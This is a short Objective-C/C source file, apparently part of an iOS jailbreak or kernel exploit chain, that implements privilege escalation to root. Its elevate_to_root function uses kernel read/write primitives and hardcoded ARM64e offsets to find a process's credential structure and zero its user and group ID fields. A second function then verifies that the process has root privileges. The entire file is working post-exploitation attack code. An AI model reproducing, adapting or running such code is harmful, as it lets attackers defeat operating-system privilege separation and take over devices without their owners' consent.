#import <Foundation/Foundation.h>
#include <unistd.h>
#include "kernel_rw.h"
#include "RootCheck.h"

#ifdef __cplusplus
extern "C" {
#endif

extern uint64_t kread64(uint64_t va);
extern uint32_t kread32(uint64_t va);
extern int kwrite32(uint64_t va, uint32_t val);

#ifdef __cplusplus
}
#endif

// iOS 27.x ARM64e proc / ucred data-only offsets (adjust per kernel build if needed)
#define PROC_UCRED_OFFSET   0x1A8ULL
#define UCRED_CR_UID_OFF    0x18ULL
#define UCRED_CR_RUID_OFF   0x1CULL
#define UCRED_CR_SVUID_OFF  0x20ULL
#define UCRED_CR_RGID_OFF   0x28ULL
#define UCRED_CR_SVGID_OFF  0x2CULL

static uint64_t gElevatedUcred = 0;

int elevate_to_root(uint64_t proc_addr) {
    if (proc_addr == 0) return -1;

    uint64_t ucred_ptr = kread64(proc_addr + PROC_UCRED_OFFSET);
    if (ucred_ptr == 0) return -1;

    // Strip PAC bits if present on ARM64e pointer
    ucred_ptr |= 0xFFFFFF8000000000ULL;

    bool ok = true;
    ok &= kwrite32(ucred_ptr + UCRED_CR_UID_OFF, 0);
    ok &= kwrite32(ucred_ptr + UCRED_CR_RUID_OFF, 0);
    ok &= kwrite32(ucred_ptr + UCRED_CR_SVUID_OFF, 0);
    ok &= kwrite32(ucred_ptr + UCRED_CR_RGID_OFF, 0);
    ok &= kwrite32(ucred_ptr + UCRED_CR_SVGID_OFF, 0);

    if (!ok) return -1;

    gElevatedUcred = ucred_ptr;
    return verify_root_privileges() ? 0 : -1;
}

bool verify_root_privileges(void) {
    if (getuid() == 0 && geteuid() == 0) {
        return true;
    }
    if (gElevatedUcred != 0) {
        uint32_t cr_uid = kread32(gElevatedUcred + UCRED_CR_UID_OFF);
        uint32_t cr_svuid = kread32(gElevatedUcred + UCRED_CR_SVUID_OFF);
        return (cr_uid == 0 && cr_svuid == 0);
    }
    return false;
}
